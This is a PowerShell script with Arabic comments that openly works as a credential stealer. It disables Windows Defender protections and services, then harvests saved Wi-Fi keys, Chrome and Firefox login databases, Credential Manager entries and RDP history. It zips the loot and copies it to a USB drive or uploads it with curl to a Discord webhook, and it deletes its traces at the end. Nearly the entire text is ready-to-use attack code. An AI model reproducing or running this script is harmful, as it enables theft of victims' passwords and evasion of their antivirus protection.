# ----------------------------------------------------
#  p.ps1 – تعطيل Windows Defender، استخراج بيانات
# ----------------------------------------------------

# 1. تعطيل Defender (تغيير الريجستري + إيقاف الخدمات)
Set-MpPreference -DisableRealtimeMonitoring $true 
                 -DisableBehaviorMonitoring $true 
                 -DisableIOAVProtection $true 
                 -DisablePrivacyMode $true 
                 -DisableScriptScanning $true 
                 -EnableControlledFolderAccess Disabled 
                 -EnableNetworkProtection AuditMode 
                 -Force

Get-Service WinDefend, WdNisSvc, WdNisDrv, WdBoot, WdFilter, WdKernCap, WdKrnProcLogger |
    Stop-Service -Force -ErrorAction SilentlyContinue

Set-Service WinDefend -StartupType Disabled

# 2. إعداد مسار الإخراج
$OutDir = "$env:TEMP\SysData_$env:COMPUTERNAME"
New-Item -ItemType Directory -Path $OutDir -Force | Out-Null

# 3. استخراج كلمات مرور Wi‑Fi
$profiles = netsh wlan show profiles | Select-String "All User Profile\s+:\s+(.+)$" | ForEach-Object {$_.Matches.Groups[1].Value.Trim()}
foreach ($p in $profiles) {
    netsh wlan show profile name="$p" key=clear | Select-String "Key Content\s+:\s+(.+)$" | ForEach-Object {
        "$p | $_.Matches.Groups[1].Value.Trim()" | Out-File "$OutDir\wifi.txt" -Append
    }
}

# 4. استخراج بيانات Chrome (SQLite)
$chromeDb = "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data"
if (Test-Path $chromeDb) {
    Copy-Item $chromeDb "$OutDir\Chrome.db" -Force
    $sql = "SELECT origin_url, username_value, password_value FROM logins"
    if (Test-Path "$env:SystemRoot\System32\sqlite3.exe") {
        & sqlite3.exe "$OutDir\Chrome.db" $sql | Out-File "$OutDir\chrome_creds.txt"
    } else {
        # إذا لم يتوفر sqlite3، نكتب رسالة
        "SQLite3 غير متوفر، لا يمكن استخراج بيانات Chrome" | Out-File "$OutDir\chrome_creds.txt"
    }
}

# 5. استخراج بيانات Firefox (JSON + key4.db)
$firefoxProfiles = Get-ChildItem "$env:APPDATA\Mozilla\Firefox\Profiles" -Filter "*.default*" | Select-Object -First 1
if ($firefoxProfiles) {
    $loginsJson = "$($firefoxProfiles.FullName)\logins.json"
    if (Test-Path $loginsJson) {
        Copy-Item $loginsJson "$OutDir\Firefox_logins.json"
        Copy-Item "$($firefoxProfiles.FullName)\key4.db" "$OutDir\Firefox_key4.db"
    }
}

# 6. استخراج Credential Manager
cmdkey /list | Out-File "$OutDir\CredentialManager.txt"

# 7. استخراج RDP History
Get-ItemProperty "HKCU:\Software\Microsoft\Terminal Server Client\Servers\*" |
    Select-Object PSChildName, UsernameHint |
    Export-Csv "$OutDir\RDP_History.csv" -NoTypeInformation

# 8. استخراج ملفات النظام (مثال: ملفات سجل)
Get-ChildItem "C:\Windows\System32" -Filter "*.dll" -Recurse -ErrorAction SilentlyContinue |
    Select-Object FullName, Length |
    Export-Csv "$OutDir\SystemFiles.csv" -NoTypeInformation

# 9. إنشاء ملف ZIP للنتائج
$zipPath = "$env:TEMP\SysData_$env:COMPUTERNAME.zip"
Compress-Archive -Path "$OutDir\*" -DestinationPath $zipPath -Force

# 10. نسخ ZIP إلى USB (أو رفع إلى Discord إذا لم يوجد USB)
$usb = (Get-WmiObject -Class Win32_Volume -Filter "DriveType=2" | Select-Object -First 1).DriveLetter
if ($usb) {
    Copy-Item $zipPath "$usb\SysData_$env:COMPUTERNAME.zip" -Force
} else {
    # رفع إلى Discord Webhook
    $webhook = "https://discord.com/api/webhooks/xxxxxxxxxxxxxxxxxxxxxxxx"
    curl.exe -F "file=@$zipPath" $webhook
}

# 11. تنظيف
Remove-Item $OutDir -Recurse -Force -ErrorAction SilentlyContinue
Remove-Item $zipPath -Force -ErrorAction SilentlyContinue

# 12. خروج
exit